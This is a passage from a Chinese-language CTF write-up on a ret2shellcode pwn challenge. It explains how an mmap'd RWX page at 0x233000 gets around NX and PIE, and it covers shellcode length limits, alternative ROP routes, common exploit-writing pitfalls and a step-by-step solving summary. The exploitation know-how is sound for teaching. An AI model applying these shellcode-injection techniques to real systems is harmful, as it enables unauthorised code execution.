pwndbg> p/x *(void **)($rbp-8)
$1 = 0x233000
```

如果这里不是 `0x233000`，那 payload 里的返回地址就要跟着改；但这题的目的是让你相信“它确实是固定的”，所以一般不会变。

### 5. 为什么 NX 拦不住 `PROT_EXEC`

NX（No eXecute）在 x86-64 上对应页表里的 XD 位。它控制的是**每一页能不能被取指执行**。

- 栈、堆默认映射成 `rw-`，没有 `x`，所以 NX 能拦住“把 shellcode 放栈上执行”；
- `mmap` 的 `prot = 7` 显式带了 `PROT_EXEC`，内核就把这一页映射成 `rwx`，XD 位是清掉的。

所以 NX 不是“禁止一切非代码段执行”，而是“默认不给执行权限”。只要程序自己申请了可执行内存，NX 就管不着。

这也是为什么看 `checksec` 不能只看结论，还要看程序**怎么管理内存**。看到 `mmap`、`mprotect`，就要多留个心眼。

### 6. shellcode 的大小和长度限制

`shellcraft.sh()` 在 amd64 上生成的 shellcode 大约是 **48 字节**（不同 pwntools 版本可能略有差异）。这题的第一次 `read` 上限是 `0x100 = 256` 字节，绰绰有余。

如果 shellcode 超过 `0x100`，`read` 只会读前 256 字节，后面的代码不会写进去，执行到一半就会崩。遇到这种情况，常见做法是：

- 换更短的 shellcode；
- 分成多次 `read` 写入；
- 找一个更大的缓冲区。

可以用 `len(shellcode)` 确认长度：

```python
shellcode = asm(shellcraft.sh())
print(len(shellcode))
```

### 7. 如果 `mmap` 的权限不是 7

| `prot` | 权限 | 结果 |
| --- | --- | --- |
| `7` | `rwx` | 可以直接执行 shellcode |
| `5` | `r-x` | 可执行但不可写，`read` 写不进去 |
| `3` | `rw-` | 可写但不可执行，NX 生效，shellcode 跑不起来 |
| `1` | `r--` | 只读，什么都干不了 |

如果是 `rw-`，就得走 ROP：泄漏 libc、找 gadget、构造链。这也是为什么这题的条件算“白给”。

### 8. 如果输入函数换成 `gets` / `strcpy`

这题两次都是 `read`，二进制安全，`\x00` 和 `\n` 都能原样写进去。

如果换成 `gets` 或 `strcpy`：

- `\x00` 会被当成字符串结束，shellcode 和 payload 都可能被截断；
- `\n` 在 `gets` 里会结束输入。

这时候就必须用 **null-free** 的 shellcode（`shellcraft` 默认就是），并且 payload 里不能出现 `\n`。这也是 CTF 里经常要检查 payload 字节的原因。

### 9. 如果这题没有 `mmap`

那 `0x233000` 就不存在，只能回到 ROP：

- 有现成后门 → ret2text；
- 有固定 PLT → ret2plt；
- 都没有 → 泄漏 libc → ret2libc。

或者，如果栈可执行（NX 关闭），可以直接把 shellcode 放栈上，返回地址指向栈。但那需要知道栈地址，通常要靠泄漏。

所以这题的 `mmap` 是出题人给的“捷径”，不是常规情况。现实中遇到 `mmap(PROT_EXEC)` 要格外警惕，这基本等于把代码执行的大门打开了。

## 几个容易踩的坑

| # | 坑 | 现象 | 正确做法 |
| --- | --- | --- | --- |
| 1 | 偏移写成 `0x28 + 8` | 返回地址少覆盖 8 字节，`ret` 跳到 `0x4141...` | `0x30 + 8 = 0x38`，别漏掉 `buf` 指针 |
| 2 | 两次 `send` 之间没有 `recvuntil` | 第一次 `read` 把 payload 一起吃掉，第二次 `read` 卡死 | 用 `Anything else?` 做同步 |
| 3 | 把 shellcode 和 payload 拼在一起发 | 同上，exp 超时 | 分两次发，中间等提示 |
| 4 | 忘了 `context(arch='amd64')` | 生成了 32 位 shellcode，执行时非法指令 | 在 `shellcraft.sh()` 之前设置 `arch` 和 `os` |
| 5 | 在 PIE 下还去 IDA 抄程序地址 | 运行时地址对不上，跳到错误位置 | 这题只需要 `0x233000`，不需要程序内地址 |
| 6 | 用 `p32` 打包 `0x233000` | 地址被截断，`ret` 跳到错误位置 | 64 位一律 `p64` |
| 7 | 没验证 `mmap` 地址 | 本地/远程环境不同，`0x233000` 可能不是映射起点 | gdb `vmmap` 确认，或看 `[rbp-8]` |
| 8 | shellcode 超过 `0x100` | 只写进去前 256 字节，执行到一半崩 | `len(shellcode)` 检查，必要时分段写 |
| 9 | 远程忘了 TLS | 连接重置或收不到提示 | 平台要求时加 `ssl=True, sni=HOST` |
| 10 | 只看 `checksec` 就下结论 | 以为 NX + PIE 只能 ROP，错过 RWX 页 | 一定看 `main` 里有没有 `mmap` / `mprotect` |

还有一个更细的坑：理论上第一次 `read` 也可能只读到**一部分** shellcode（TCP 不保证一次 `send` 对应一次 `read`），剩下部分会被第二次 `read` 当成 payload 读走。一次 48 字节的小包在正常网络里几乎总是一起到，但如果远程偶发失败，先排查同步，再怀疑拆包。

## 完整流程速查

| 步骤 | 目的 | 操作 | 结果 |
| --- | --- | --- | --- |
| 1 | 看类型 | `file ./pwn` | 64 位 PIE、动态链接、not stripped |
| 2 | 看保护 | `checksec --file=pwn` | Full RELRO / No Canary / NX / PIE |
| 3 | 找入口 | IDA 看 `main` | `mmap(0x233000, 0x1000, 7, 34, -1, 0)` |
| 4 | 看懂 mmap | `prot = 7`，`flags = 0x22` | 得到一块 RWX 匿名页 |
| 5 | 找溢出 | 第二次 `read(0, v4, 0x100)` | `v4[40]` 溢出 |
| 6 | 算偏移 | `v4` 在 `rbp-0x30` | `0x30 + 8 = 0x38` |
| 7 | 生成 shellcode | `asm(shellcraft.sh())` | 约 48 字节 `execve("/bin/sh")` |
| 8 | 确认地址 | gdb `vmmap` | `0x233000` 是 `rwx` |
| 9 | 写 exp | 两段发送 + 同步 | shellcode → `0x233000`，返回地址 → `0x233000` |
| 10 | 拿 flag | `cat /flag` | `CTF2{...}` |

## 小结

这题看起来保护很吓人，实际上程序自己把路铺好了。把整道题拆开，其实就四件事：

1. **`checksec` 只是默认保护，不是程序运行时的全部。** 程序自己 `mmap` 了一块 `rwx` 页，NX 就管不到它；这块页也不在 PIE 的随机化范围里。
2. **ret2shellcode 需要三个条件**：一块可执行内存、能把它写进去、能跳过去。这题三个条件全满足。
3. **偏移要按编译器的实际布局算**：`v4` 后面还有 `buf` 指针，所以是 `0x30 + 8`，不是 `0x28 + 8`。
4. **两次输入之间要同步**：TCP 是字节流，`read` 不会等凑满 `0x100`；不 `recvuntil` 就可能让第一次 `read` 把 payload 吃掉。

如果只记一句话：**看到 `mmap` 的 `prot` 是 `7`，先别管 NX，先想想能不能塞 shellcode。**

最后留三个问题，你可以自己想一想：

1. 如果 `mmap` 的 `prot` 改成 `3`（可读写但不可执行），这题还能怎么打？需要先泄漏什么？
2. 如果第一次 `read` 只允许读 8 字节，而你的 shellcode 有 48 字节，你会怎么把完整的 shellcode 送进去？
3. 如果这是 32 位程序，shellcode 和 exp 会怎么变？还需要 `mmap` 吗？

下一步可以试试：没有 `mmap` 的 ret2libc、开了 PIE 但能泄漏地址的 ret2plt，或者把 shellcode 换成 `shellcraft.cat('/flag')`，看看能不能少一步交互。
